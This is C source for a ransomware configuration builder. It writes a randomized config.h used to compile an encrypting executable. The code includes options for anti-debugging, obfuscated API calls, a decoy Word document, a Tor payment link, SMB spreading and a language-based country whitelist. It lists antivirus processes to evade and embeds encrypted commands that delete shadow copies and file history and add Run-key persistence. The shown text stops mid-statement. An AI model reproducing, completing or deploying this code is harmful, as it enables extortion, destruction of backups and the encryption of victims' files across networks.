
#define _CRT_SECURE_NO_WARNINGS

#include <stdbool.h>

#define bool int
#define false 0
#define true 1

#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <malloc.h>
#include <time.h>
#include <wincrypt.h>
#include <math.h>


#pragma warning(disable : 4996)

#define R_RSA2048BIT_KEY 0x8000000
#define R_FORCEINLINE __forceinline


//CryptGenRandom

static uint32_t R_FORCEINLINE _RCodeEncrypt(const void* Source, void* Dest, uint32_t Size, uint32_t _Seed);
static uint32_t RCalcHashStringLowerCaseW(const wchar_t* ptr);
int base64_encode(bool isUrl, bool AddEq, uint8_t* SrcData, size_t SrcDataSize, char* DestStr, size_t DestStrSize);
int base64_decode(bool IsUrl, bool IsReadEq, const char* src_string, size_t input_length, void* dst_buf, size_t size_dst_buf);
static void EncryptString(
	FILE* DestFile,
	char* Src,
	size_t Len,
	char* VarName,
	uint8_t EntropySameByte
);

static void EncryptString2(
	FILE* DestFile,
	char* Src,
	size_t Len,
	char* VarName,
	uint8_t EntropySameByte
);

static void Rsrand(unsigned int _Seed);
static int Rrand(void);

static void PrintHelp() {
	printf(
		"Use: r_config.exe <options> <output r project dir>\n"
		" Generate config.h file for <output r project dir> for compile random r exe\n"
		" In r project dir must placed public_key.txt and DocPayload.doc\n"
		" List of available options:\n"
		"  -a Disable antidebug\n"
		"  -w With doc payload(Show included DocPayload.doc from project dir for user)\n"
		"  -m Show error message instead open document\n"
		"  -e <antientropy val> Antientropy value: adding random zero after each encrypted string(default 80)\n"
		"  -z Antientropy: add zero after each encrypted byte\n"
		"  -t Is encrypted strings add in table\n"
		"  -o Obfuscate all WINAPI calls\n"
		"  -u <Tor onion link> Tor onion link for pay key(default example_onion_tor_link.onion)\n"
		"  -s <Time wait> Wait milliseconds time before encrypt\n"
		"  -k <Time wait> Wait milliseconds time not moved cursor before encrypt\n"
		"  -h Use hash for skip blacklist system files and dirs(used for more antisignature analys)\n"
		"  -q Disable random garbage calls(system procedures)\n"
		"  -r Disable random garbage nops\n"
		"  -y Without WNet encrypt/decrypt\n"
		"  -i Without Net(SMB) encrypt/decrypt\n"
		"  -p Net(SMB) encrypt without arp and netstat commands(only \"net view\" command)\n"
		"  -d Without mounting hidden volumes (mountvol command not executed)\n"
		"  -f Use only single thread for encrypting/decrypting\n"
		"  -n Compile in non tested mode(Warning! Without this flag not encrypt files)\n"
		"  -b <Lang ID> Add country in witelist (not installed in system where default language is Lang ID) example: -b LANG_ENGLISH"
	);
}

BOOL IsDisableAntidebug = FALSE;
BOOL IsIncludeDocPaylod = FALSE;
BOOL IsZeroAfterEachEncriptedByte = FALSE;
BOOL IsShowErrorInsteadOpenDoc = FALSE;
BOOL IsEncryptedStringsInTable = FALSE;
BOOL IsObfuscateAllWinapiCalls = FALSE;
BOOL IsCompileInNonTested = FALSE;
BOOL IsUseHashForSkipFiles = FALSE;
BOOL IsDisableGarbageCalls = FALSE;
BOOL IsDisableGarbageNops = FALSE;
BOOL IsWithoutWNetEncrypt = FALSE;
BOOL IsWithoutNetEncrypt = FALSE;
BOOL IsWithoutArpAndNetstat = FALSE;
BOOL IsWithoutMountVolume = FALSE;
BOOL IsUseOnlySingleThread = FALSE;


DWORD WaitTimeBeforeEncrypt = 0;
DWORD WaitTimeCursorNotMovedBeforeEncrypt = 0;
int AntientropyValue = 80;
char **LanguageWhitelist = NULL;
int CountLanguageWhitelist = 0;

// array of blacklisted filenames or dirs
static const WCHAR *BlacklistDirsAndFiles[] = {
	L".",
	L"..",
	L"AppData",
	L"Boot",
	L"Windows",
	L"Windows.old",
	L"Tor Browser",
	L"Internet Explorer",
	L"Google",
	L"Opera",
	L"Opera Software",
	L"Mozilla",
	L"Mozilla Firefox",
	L"$Recycle.Bin",
	L"ProgramData",
	L"All Users",
	L"Default",
	L"Default User",
	L"autorun.inf",
	L"boot.ini",
	L"bootfont.bin",
	L"bootsect.bak",
	L"bootnxt",
	L"bootmgr",
	L"bootmgr.efi",
	L"bootmgfw.efi",
	L"desktop.ini",
	L"iconcache.db",
	L"ntldr",
	L"ntuser.dat",
	L"ntuser.dat.log",
	L"ntuser.ini",
	L"thumbs.db",
	L"Program Files",
	L"Program Files (x86)",
	L"Application Data",
	L"#recycle"
};

//Blacklist of not encrypt extensions
static const WCHAR* BlacklistExtensions[] = {
	L".lnk",
	L".exe",
	L".dll",
	L".ini",
	L".sys",
	L".com",
	L".bat"
};


//List antiviruses for Anti-PDM encrypting
static const WCHAR* ListAV[] = {
	//TrandMicro
	L"sfctlcom.exe",
	L"protoolbarupdate.exe",
	L"tmproxy.exe",
	L"tmpfw.exe",
	L"tmbmsrv.exe",
	L"ufseagnt.exe",
	L"uiseagnt.exe",
	L"ufnavi.exe",
	L"uiwatchdog.exe",

	//AVG
	L"avgam.exe",
	L"avgcsrvx.exe",
	L"avgfws9.exe",
	L"avgemc.exe",
	L"avgrsx.exe",
	L"avgchsvx.exe",
	L"avgtray.exe",
	L"avgui.exe",

	// Kaspersky
	L"avp.exe",
	L"avpui.exe",
};


int main(int argc, char* argv[]) {

	//uint8_t fff[] = {1,2,3, 4, 5, 6, 7,8,9,10,11,12, 13};
	//char DstBuf[255], DecodedData[255];
	//int leng = base64_encode(true, false, fff, sizeof(fff), DstBuf, 255);
	//int len2 = base64_decode(true, false, DstBuf, 0, DecodedData, 255);


	Rsrand((unsigned int)(__rdtsc() & 0x00000000ffffffffull));

	int NumArgs = 0;
	LPWSTR* Argv = CommandLineToArgvW(GetCommandLineW(), &NumArgs);

	int CountTorLinks = 0;
	wchar_t** TorOnionLinks = NULL;
	wchar_t* OutputRProjectDirW = NULL;
	char* Base64EncryptedValue = NULL;
	char* StringForEncrypt = NULL;
	wchar_t* InputExeFileName = NULL;
	wchar_t* StringForHash = NULL;
	size_t WordDocumentLength = 0;
	char* WordDocument = NULL;
	if (argc <= 1) {
		fprintf(stderr, "Not have arguments\n");
		PrintHelp();
		return 1;
	}

	for (int i = 1, m = argc; i < m; i++) {
		if (!stricmp(argv[i], "-a")) {
			IsDisableAntidebug = TRUE;
		} else if (!stricmp(argv[i], "-w")) {
			IsIncludeDocPaylod = TRUE;
		} else if (!stricmp(argv[i], "-z")) {
			IsZeroAfterEachEncriptedByte = TRUE;
		} else if (!stricmp(argv[i], "-m")) {
			IsShowErrorInsteadOpenDoc = TRUE;
		} else if (!stricmp(argv[i], "-t")) {
			IsEncryptedStringsInTable = TRUE;
		} else if (!stricmp(argv[i], "-o")) {
			IsObfuscateAllWinapiCalls = TRUE;
		} else if (!stricmp(argv[i], "-n")) {
			IsCompileInNonTested = TRUE;
		} else if (!stricmp(argv[i], "-h")) {
			IsUseHashForSkipFiles = TRUE;
		} else if (!stricmp(argv[i], "-q")) {
			IsDisableGarbageCalls = TRUE;
		} else if (!stricmp(argv[i], "-r")) {
			IsDisableGarbageNops = TRUE;
		} else if (!stricmp(argv[i], "-y")) {
			IsWithoutWNetEncrypt = TRUE;
		} else if (!stricmp(argv[i], "-i")) {
			IsWithoutNetEncrypt = TRUE;
		} else if (!stricmp(argv[i], "-p")) {
			IsWithoutArpAndNetstat = TRUE;
		} else if (!stricmp(argv[i], "-d")) {
			IsWithoutMountVolume = TRUE;
		} else if (!stricmp(argv[i], "-f")) {
			IsUseOnlySingleThread = TRUE;
		}else if (!stricmp(argv[i], "-s")) {
			i++;
			if (i >= m) {
				fprintf(stderr, "Invalid wait time before encrypt\n");
				PrintHelp();
				return 1;
			}
			sscanf(argv[i], "%u", &WaitTimeBeforeEncrypt);
		} else if (!stricmp(argv[i], "-k")) {
			i++;
			if (i >= m) {
				fprintf(stderr, "Invalid cursor not moved wait time before encrypt\n");
				PrintHelp();
				return 1;
			}
			sscanf(argv[i], "%u", &WaitTimeCursorNotMovedBeforeEncrypt);
		} else if (!stricmp(argv[i], "-e")) {
			i++;
			if (i >= m) {
				fprintf(stderr, "Invalid antientropy arguments\n");
				PrintHelp();
				return 1;
			}
			sscanf(argv[i], "%i", &AntientropyValue);
		} else if (!stricmp(argv[i], "-u")) {
			i++;
			if (i >= m) {
				fprintf(stderr, "Invalid tor onion link\n");
				PrintHelp();
				return 1;
			}
			TorOnionLinks = (wchar_t**)realloc(TorOnionLinks, sizeof(wchar_t*) * (CountTorLinks + 1));
			TorOnionLinks[CountTorLinks] = Argv[i];
			CountTorLinks++;
		} else if (!stricmp(argv[i], "-b")) {
			i++;
			if (i >= m) {
				fprintf(stderr, "Invalid lang whitelist\n");
				PrintHelp();
				return 1;
			}
			LanguageWhitelist = realloc(LanguageWhitelist, (CountLanguageWhitelist + 1) * sizeof(LanguageWhitelist[0]));
			LanguageWhitelist[CountLanguageWhitelist] = argv[i];
			CountLanguageWhitelist++;
		} else {
			OutputRProjectDirW = Argv[i];
		}
	}

	if (OutputRProjectDirW == NULL) {
		fprintf(stderr, "Invalid arguments: need output project dir name (syntax: r_config.exe <options> <output r project dir>)\n");
		PrintHelp();
		return 1;
	}

	if (CountTorLinks <= 0) {
		CountTorLinks = 1;
		TorOnionLinks = (wchar_t**)malloc(sizeof(wchar_t*) * CountTorLinks);
		TorOnionLinks[0] = L"example_onion_tor_link.onion";
	}

	//Create Settings.h

	wchar_t ConfighPath[MAX_PATH + MAX_PATH] = { 0 };
	wcscpy(ConfighPath, OutputRProjectDirW);
	size_t EndOpPath = wcslen(ConfighPath);
	if ((EndOpPath > 1) && (ConfighPath[EndOpPath - 1] != L'\\')) {
		wcscat(ConfighPath, L"\\");
	}
	wcscat(ConfighPath, L"config.h");

	wchar_t PublicKeyPath[MAX_PATH + MAX_PATH] = { 0 };
	wcscpy(PublicKeyPath, OutputRProjectDirW);
	EndOpPath = wcslen(PublicKeyPath);
	if ((EndOpPath > 1) && (PublicKeyPath[EndOpPath - 1] != L'\\')) {
		wcscat(PublicKeyPath, L"\\");
	}
	wcscat(PublicKeyPath, L"public_key.txt");


	wchar_t DocFilePath[MAX_PATH + MAX_PATH] = { 0 };
	if (IsIncludeDocPaylod) {
		wcscpy(DocFilePath, OutputRProjectDirW);
		EndOpPath = wcslen(DocFilePath);
		if ((EndOpPath > 1) && (DocFilePath[EndOpPath - 1] != L'\\')) {
			wcscat(DocFilePath, L"\\");
		}
		wcscat(DocFilePath, L"DocPayload.doc");
	}
	FILE* OutputConfigh = _wfopen(ConfighPath, L"wt");
	if (OutputConfigh == NULL) {
		wprintf(L"Cannot create output Settings.h file (%s)", ConfighPath);
		return 1;
	}

	FILE* PublicKeyFile = _wfopen(PublicKeyPath, L"rb");
	if (PublicKeyFile == NULL) {
		wprintf(L"Erorr: fopen() failed. Public key file do not open \"%s\".", PublicKeyPath);
		return 1;
	}
	fseek(PublicKeyFile, 0, SEEK_END);
	size_t PublicKeyLength = ftell(PublicKeyFile);
	fseek(PublicKeyFile, 0, SEEK_SET);
	char* PublicKey = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, PublicKeyLength + 5);
	if (fread(PublicKey, 1, PublicKeyLength, PublicKeyFile) < 1) {
		wprintf(L"Erorr: fread() failed. Public key file do not read.");
		return 1;
	}
	fclose(PublicKeyFile);

	if (IsIncludeDocPaylod) {
		FILE* DocFile = _wfopen(DocFilePath, L"rb");
		if (DocFile == NULL) {
			wprintf(L"Erorr: fopen() failed. Doc file cannot open \"%s\".", PublicKeyPath);
			return 1;
		}
		fseek(DocFile, 0, SEEK_END);
		WordDocumentLength = ftell(DocFile);
		fseek(DocFile, 0, SEEK_SET);
		WordDocument = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, WordDocumentLength + 5);
		if (fread(WordDocument, 1, WordDocumentLength, DocFile) < 1) {
			wprintf(L"Erorr: fread() failed. Word document cannot read.");
			return 1;
		}
		fclose(DocFile);
	}

	Sleep(0);
	Rsrand((unsigned int)(__rdtsc() & 0x00000000ffffffffull));

	fprintf(OutputConfigh, "#pragma once\n");

	fprintf(OutputConfigh, "#ifndef _DEBUG\n", Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#pragma comment(linker,\"/BASE:0x%x\")\n", 0x300000 + (Rrand() % 1000) * 0x10000);
	fprintf(OutputConfigh, "#endif\n");

	fprintf(OutputConfigh, "#define R_RANDOM1 %uu\n", Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#define R_RANDOM2 %uu\n", Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#define R_RANDOM3 %uu\n", Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#define R_RANDOM4 %uu\n", Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#define R_RANDOM5 %uu\n", Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#define R_RANDOM6 %uu\n", Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#define R_RANDOM7 %uu\n", Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#define R_RANDOM8 %uu\n", Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#define R_RANDOM9 %uu\n", Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#define R_RANDOM10 %uu\n", Rrand()* Rrand() + Rrand());

	fprintf(OutputConfigh, "#define R_RANDOM_ARRAY_SIZE_1 %u\n", 1 + ((uint32_t)Rrand()) % 100u);
	fprintf(OutputConfigh, "#define R_RANDOM_ARRAY_SIZE_2 %u\n", 1 + ((uint32_t)Rrand()) % 100u);
	fprintf(OutputConfigh, "#define R_RANDOM_ARRAY_SIZE_3 %u\n", 1 + ((uint32_t)Rrand()) % 100u);
	fprintf(OutputConfigh, "#define R_RANDOM_ARRAY_SIZE_4 %u\n", 1 + ((uint32_t)Rrand()) % 100u);


	fprintf(OutputConfigh, "#define R_RANDOM_ADD_ARRAY_SIZE_1 %u\n", 1 + ((uint32_t)Rrand()) % 30u);
	fprintf(OutputConfigh, "#define R_RANDOM_ADD_ARRAY_SIZE_2 %u\n", 1 + ((uint32_t)Rrand()) % 30u);
	fprintf(OutputConfigh, "#define R_RANDOM_ADD_ARRAY_SIZE_3 %u\n", 1 + ((uint32_t)Rrand()) % 30u);

	if (IsObfuscateAllWinapiCalls) {
		fprintf(OutputConfigh, "#define R_FUNCTIONS_IMPORT_RAND1 0xffffffffu\n");
		fprintf(OutputConfigh, "#define R_FUNCTIONS_IMPORT_RAND2 0xffffffffu\n");
		fprintf(OutputConfigh, "#define R_FUNCTIONS_IMPORT_RAND3 0xffffffffu\n");
		fprintf(OutputConfigh, "#define R_FUNCTIONS_IMPORT_RAND4 0xffffffffu\n");
	} else {
		fprintf(OutputConfigh, "#define R_FUNCTIONS_IMPORT_RAND1 %uu\n", ((uint32_t)Rrand())* ((uint32_t)Rrand()) + ((uint32_t)Rrand()));
		fprintf(OutputConfigh, "#define R_FUNCTIONS_IMPORT_RAND2 %uu\n", ((uint32_t)Rrand())* ((uint32_t)Rrand()) + ((uint32_t)Rrand()));
		fprintf(OutputConfigh, "#define R_FUNCTIONS_IMPORT_RAND3 %uu\n", ((uint32_t)Rrand())* ((uint32_t)Rrand()) + ((uint32_t)Rrand()));
		fprintf(OutputConfigh, "#define R_FUNCTIONS_IMPORT_RAND4 %uu\n", ((uint32_t)Rrand())* ((uint32_t)Rrand()) + ((uint32_t)Rrand()));
	}

	uint32_t DocPayloadEncryptionKey = (uint32_t)(Rrand()* Rrand() + Rrand());
	fprintf(OutputConfigh, "#define R_DOC_PAYLOAD_KEY %uu\n", DocPayloadEncryptionKey);

	fprintf(OutputConfigh, "#define R_FUNCTION_HASH_ADD %uu\n", Rrand()* Rrand() + Rrand());

	fprintf(OutputConfigh, "#define R_PROCESS_ENUM_HASH_XOR %uu\n", Rrand()* Rrand() + Rrand());

	fprintf(OutputConfigh, "#define R_API_HASH %uu\n", Rrand()* Rrand() + Rrand());

	fprintf(OutputConfigh, "#define R_RAND_CALL_TYPES %uu\n", Rrand()* Rrand() + Rrand());

	
#define IDENTIFICATOR_FOR_FILE_OR_REG 0x32AC56BBu
#define IDENTIFICATOR_FOR_AES_KEY_HASH 0x0378A9B8u
#define IDENTIFICATOR_FOR_EXE 0x95BA7816u
	uint32_t IdentKey = Rrand()* Rrand() + Rrand();

	fprintf(OutputConfigh, "#define R_UINT32_ENCRYPTING_KEY %uu\n", IdentKey);

	uint32_t IdentVal = IDENTIFICATOR_FOR_FILE_OR_REG;
	uint32_t IdentRes = IdentVal ^ IdentKey;

	fprintf(OutputConfigh, "#define IDENTIFICATOR_FOR_FILE_OR_REG_V %uu\n", IdentRes);

	IdentVal = IDENTIFICATOR_FOR_AES_KEY_HASH;
	IdentRes = IdentVal ^ IdentKey;

	fprintf(OutputConfigh, "#define IDENTIFICATOR_FOR_AES_KEY_HASH_V %uu\n", IdentRes);

	IdentVal = IDENTIFICATOR_FOR_EXE;
	IdentRes = IdentVal ^ IdentKey;

	fprintf(OutputConfigh, "#define IDENTIFICATOR_FOR_EXE_V %uu\n", IdentRes);

	unsigned DocFileNumber = (unsigned)Rrand() * (unsigned)Rrand() + (unsigned)Rrand();
	wchar_t TempDocName[50];
	wchar_t TempDirDocumentName[255];
	wchar_t StartDocumentCmdLine[255];
	wchar_t MutexName1[50];
	wchar_t MutexName2[50];
	wchar_t FakeLibName[50];
	wchar_t WndClassName[50];

	wsprintf(TempDocName, L"%u.doc", DocFileNumber);
	wsprintf(TempDirDocumentName, L"%%TEMP%%\\%s", TempDocName);
	wsprintf(StartDocumentCmdLine, L"%%WINDIR%%\\System32\\cmd.exe /C \"%%TEMP%%\\%s\"", TempDocName);
	
	wsprintf(MutexName1, L"M%u", Rrand()* Rrand() + Rrand());
	wsprintf(MutexName2, L"M2%u", Rrand()* Rrand() + Rrand());
	wsprintf(FakeLibName, L"%u.dll", Rrand()* Rrand() + Rrand());
	wsprintf(WndClassName, L"wc%u", Rrand()* Rrand() + Rrand());


	if (!IsDisableAntidebug)
		fprintf(OutputConfigh, "#define R_ENABLE_ANTIDEBUG\n");

	if(IsCompileInNonTested)
		fprintf(OutputConfigh, "#define R_COMPILE_IN_NON_TESTED\n");

	if (IsIncludeDocPaylod)
		fprintf(OutputConfigh, "#define R_INCLUDE_DOC_PAYLOAD\n");

	if (IsZeroAfterEachEncriptedByte)
		fprintf(OutputConfigh, "#define R_ZERO_AFTER_EACH_ENCRYPTED_BYTE\n");

	if(IsShowErrorInsteadOpenDoc)
		fprintf(OutputConfigh, "#define R_SHOW_ERROR_INSTEAD_OPEN_DOC\n");

	if(IsEncryptedStringsInTable)
		fprintf(OutputConfigh, "#define R_ENCRYPTED_STRINGS_IN_TABLE\n");

	if (WaitTimeBeforeEncrypt != 0)
		fprintf(OutputConfigh, "#define R_WAIT_TIME_BEFORE_ENCRYPT %uu\n", (unsigned int)WaitTimeBeforeEncrypt);

	if (WaitTimeCursorNotMovedBeforeEncrypt != 0)
		fprintf(OutputConfigh, "#define R_WAIT_CURSOR_NOT_MOVED_TIME_BEFORE_ENCRYPT %uu\n", (unsigned int)WaitTimeCursorNotMovedBeforeEncrypt);

	if (IsDisableGarbageCalls)
		fprintf(OutputConfigh, "#define R_DISABLE_GARBAGE_CALLS\n");

	if (IsDisableGarbageNops)
		fprintf(OutputConfigh, "#define R_DISABLE_GARBAGE_NOPS\n");

	if(IsWithoutWNetEncrypt)
		fprintf(OutputConfigh, "#define R_WITHOUT_WNET_ENCRYPT\n");

	if(IsWithoutNetEncrypt)
		fprintf(OutputConfigh, "#define R_WITHOUT_NET_ENCRYPT\n");

	if(IsWithoutArpAndNetstat)
		fprintf(OutputConfigh, "#define R_NET_WITHOUT_ARP_AND_NETSTAT_IP_GETTING\n");

	if(IsWithoutMountVolume)
		fprintf(OutputConfigh, "#define R_WITHOUT_MOUNT_HIDDEN_VOLUMES\n");

	if(IsUseOnlySingleThread)
		fprintf(OutputConfigh, "#define R_SINGLE_THREAD\n");

	if (CountLanguageWhitelist > 0) {
		fprintf(OutputConfigh, "#define R_IS_ENABLE_LANG_WHITELIST\n", (unsigned int)WaitTimeBeforeEncrypt);
		fprintf(OutputConfigh, "#define R_LANGID_XOR %uu\n", (unsigned int)(WORD)((((uint32_t)Rrand())* ((uint32_t)Rrand()) + ((uint32_t)Rrand())) & 0xffff));
		fprintf(OutputConfigh, "#define R_LANGUAGES_FOR_NOT_INSTALL ");
		for (int i = 0; i < CountLanguageWhitelist; i++) {
			fprintf(OutputConfigh, " case (%s ^ R_LANGID_XOR):", LanguageWhitelist[i]);
		}
		fprintf(OutputConfigh, "\n");
	}
	//Blacklist files, dirs and extensions
	if (IsUseHashForSkipFiles) {
		fprintf(OutputConfigh, "#define R_SKIP_ENUM_FILES_BY_HASH\n");
		fprintf(OutputConfigh, "#define R_BLACKLIST_XOR %uu\n", (unsigned int)(((uint32_t)Rrand())* ((uint32_t)Rrand()) + ((uint32_t)Rrand())));
		fprintf(OutputConfigh, "#define R_SWITCH_BLACKLIST_FILES_OR_DIR ");
		for (int i = 0; i < (sizeof(BlacklistDirsAndFiles) / sizeof(BlacklistDirsAndFiles[0])); i++) {
			uint32_t Hash = RCalcHashStringLowerCaseW(BlacklistDirsAndFiles[i]);
			fprintf(OutputConfigh, " case (0x%xu ^ R_BLACKLIST_XOR):", Hash);
		}
		fprintf(OutputConfigh, "\n");

		fprintf(OutputConfigh, "#define R_SWITCH_BLACKLIST_EXTENSIONS ");
		for (int i = 0; i < (sizeof(BlacklistExtensions) / sizeof(BlacklistExtensions[0])); i++) {
			uint32_t Hash = RCalcHashStringLowerCaseW(BlacklistExtensions[i]);
			fprintf(OutputConfigh, " case (0x%xu ^ R_BLACKLIST_XOR):", Hash);
		}
		fprintf(OutputConfigh, "\n");

	} else {
		wchar_t * Blacklist = (wchar_t*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (sizeof(BlacklistDirsAndFiles) / sizeof(BlacklistDirsAndFiles[0])) * 255);
		wchar_t* c = Blacklist;
		for (int i = 0; i < (sizeof(BlacklistDirsAndFiles) / sizeof(BlacklistDirsAndFiles[0])); i++, c++) {
			for (wchar_t* v = BlacklistDirsAndFiles[i]; (*c = *v) != L'\0'; v++, c++);
		}
		*c = L'\0';
		c++;
		EncryptString(
			OutputConfigh,
			Blacklist,
			((char*)c) - ((char*)Blacklist),
			"R_ENCRYPTED_BLACKLIST_DIRS_AND_FILES",
			0x00
		);

		Blacklist = (wchar_t*)HeapReAlloc(GetProcessHeap(), 0, Blacklist,(sizeof(BlacklistExtensions) / sizeof(BlacklistExtensions[0])) * 255);
		c = Blacklist;
		for (int i = 0; i < (sizeof(BlacklistExtensions) / sizeof(BlacklistExtensions[0])); i++, c++) {
			for (wchar_t* v = BlacklistExtensions[i]; (*c = *v) != L'\0'; v++, c++);
		}
		*c = L'\0';
		c++;
		EncryptString(
			OutputConfigh,
			Blacklist,
			((char*)c) - ((char*)Blacklist),
			"R_ENCRYPTED_BLACKLIST_EXTENSIONS",
			0x00
		);
	}

	fprintf(OutputConfigh, "#define R_SWITCH_AV ");
	for (int i = 0; i < (sizeof(ListAV) / sizeof(ListAV[0])); i++) {
		uint32_t Hash = RCalcHashStringLowerCaseW(ListAV[i]);
		fprintf(OutputConfigh, " case (0x%xu ^ R_PROCESS_ENUM_HASH_XOR):", Hash);
	}
	fprintf(OutputConfigh, "\n");

	EncryptString(
		OutputConfigh,
		PublicKey,
		PublicKeyLength,
		"R_ENCRYPTED_PUBLIC_KEY",
		0x00
	);


	EncryptString(
		OutputConfigh,
		TempDirDocumentName,
		wcslen(TempDirDocumentName) * sizeof(wchar_t) + sizeof(wchar_t),
		"R_ENCRYPTED_STRING_TEMP_DOC_NAME",
		0x00
	);

	EncryptString(
		OutputConfigh,
		StartDocumentCmdLine,
		wcslen(StartDocumentCmdLine) * sizeof(wchar_t) + sizeof(wchar_t),
		"R_ENCRYPTED_STRING_CMD_LINE_FOR_START_DOC_FILE",
		0x00
	);

	EncryptString(
		OutputConfigh,
		MutexName1,
		wcslen(MutexName1) * sizeof(wchar_t) + sizeof(wchar_t),
		"R_ENCRYPTED_STRING_MUTEX_NAME1",
		0x00
	);

	EncryptString(
		OutputConfigh,
		MutexName2,
		wcslen(MutexName2) * sizeof(wchar_t) + sizeof(wchar_t),
		"R_ENCRYPTED_STRING_MUTEX_NAME2",
		0x00
	);

	EncryptString(
		OutputConfigh,
		FakeLibName,
		wcslen(FakeLibName) * sizeof(wchar_t) + sizeof(wchar_t),
		"R_ENCRYPTED_STRING_FAKE_LIB_NAME",
		0x00
	);

	EncryptString(
		OutputConfigh,
		WndClassName,
		wcslen(WndClassName) * sizeof(wchar_t) + sizeof(wchar_t),
		"R_ENCRYPTED_STRING_WND_CLASS_NAME",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"cmd.exe",
		sizeof(L"cmd.exe"),
		"R_ENCRYPTED_STRING_CMD_EXE",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L".exe",
		sizeof(L".exe"),
		"R_ENCRYPTED_STRING_DOT_EXE",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"move /Y \"",
		sizeof(L"move /Y \""),
		"R_ENCRYPTED_STRING_MOVE_CMD",
		0x00
	);

	EncryptString(
		OutputConfigh,
		"net view\r\n",
		sizeof("net view\r\n"),
		"R_ENCRYPTED_STRING_NET_VIEW_CMD",
		0x00
	);

	EncryptString(
		OutputConfigh,
		"net view \\\\",
		sizeof("net view \\\\"),
		"R_ENCRYPTED_STRING_NET_VIEW_HOSTNAME_CMD",
		0x00
	);

	EncryptString(
		OutputConfigh,
		"arp -a\r\n",
		sizeof("arp -a\r\n"),
		"R_ENCRYPTED_STRING_ARP_CMD",
		0x00
	);

	EncryptString(
		OutputConfigh,
		"netstat -n\r\n",
		sizeof("netstat -n\r\n"),
		"R_ENCRYPTED_STRING_NETSTAT_CMD",
		0x00
	);

	EncryptString(
		OutputConfigh,
		"mkdir ",
		sizeof("mkdir "),
		"R_ENCRYPTED_STRING_MKDIR_CMD",
		0x00
	);

	EncryptString(
		OutputConfigh,
		"mountvol\r\n",
		sizeof("mountvol\r\n"),
		"R_ENCRYPTED_STRING_MOUNTVOL_R_N_CMD",
		0x00
	);


	EncryptString(
		OutputConfigh,
		"mountvol ",
		sizeof("mountvol "),
		"R_ENCRYPTED_STRING_MOUNTVOL_CMD",
		0x00
	);


	EncryptString(
		OutputConfigh,
		"vssadmin delete shadows /all /quiet\r\n",
		sizeof("vssadmin delete shadows /all /quiet\r\n"),
		"R_ENCRYPTED_STRING_DELETE_VOLUME_SHADOW_CMD",
		0x00
	);

	EncryptString(
		OutputConfigh,
		"FhManagew.exe -cleanup 0 -quiet\r\n",
		sizeof("FhManagew.exe -cleanup 0 -quiet\r\n"),
		"R_ENCRYPTED_STRING_DELETE_FILE_HISTORY_CMD",
		0x00
	);

	EncryptString(
		OutputConfigh,
		"exit\r\n",
		sizeof("exit\r\n"),
		"R_ENCRYPTED_STRING_EXIT_CMD",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Error: this document don't supported.",
		sizeof(L"Error: this document don't supported."),
		"R_ENCRYPTED_STRING_DOC_ERROR_MASSAGE",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"%SystemDrive%\\",
		sizeof(L"%SystemDrive%\\"),
		"R_ENCRYPTED_STRING_SYSTEMDRIVE",
		0x00
	);

	EncryptString(
		OutputConfigh,
		"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /f /t REG_SZ /v ",
		sizeof("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /f /t REG_SZ /v "),
		"R_ENCRYPTED_STRING_REG_ADD_IN_RUN",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Advapi32.dll",
		sizeof(L"Advapi32.dll"),
		"R_ENCRYPTED_STRING_ADVAPI32_DOT_DLL",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"User32.dll",
		sizeof(L"User32.dll"),
		"R_ENCRYPTED_STRING_USER32_DOT_DLL",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Gdi32.dll",
		sizeof(L"Gdi32.dll"),
		"R_ENCRYPTED_STRING_GDI32_DOT_DLL",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Shell32.dll",
		sizeof(L"Shell32.dll"),
		"R_ENCRYPTED_STRING_SHELL32_DOT_DLL",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Netapi32.dll",
		sizeof(L"Netapi32.dll"),
		"R_ENCRYPTED_STRING_NETAPI32_DOT_DLL",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Mpr.dll",
		sizeof(L"Mpr.dll"),
		"R_ENCRYPTED_STRING_MPR_DOT_DLL",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"%APPDATA%\\",
		sizeof(L"%APPDATA%\\"),
		"R_ENCRYPTED_STRING_APPDATA_SLASH",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L".rrr",
		sizeof(L".rrr"),
		"R_ENCRYPTED_STRING_DOT_RRR",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Invalid key",
		sizeof(L"Invalid key"),
		"R_ENCRYPTED_STRING_INVALID_KEY",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Invalid key, not decrypt",
		sizeof(L"Invalid key, not decrypt"),
		"R_ENCRYPTED_STRING_INVALID_KEY_NOT_DECRYPT",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Decrypting process... Window maybe is not responding, just wait...",
		sizeof(L"Decrypting process... Window maybe is not responding, just wait..."),
		"R_ENCRYPTED_STRING_DECRYPTING_PROCESS",
		0x00
	);
	
	EncryptString(
		OutputConfigh,
		L"Decrypt done, all files decrypted!",
		sizeof(L"Decrypt done, all files decrypted!"),
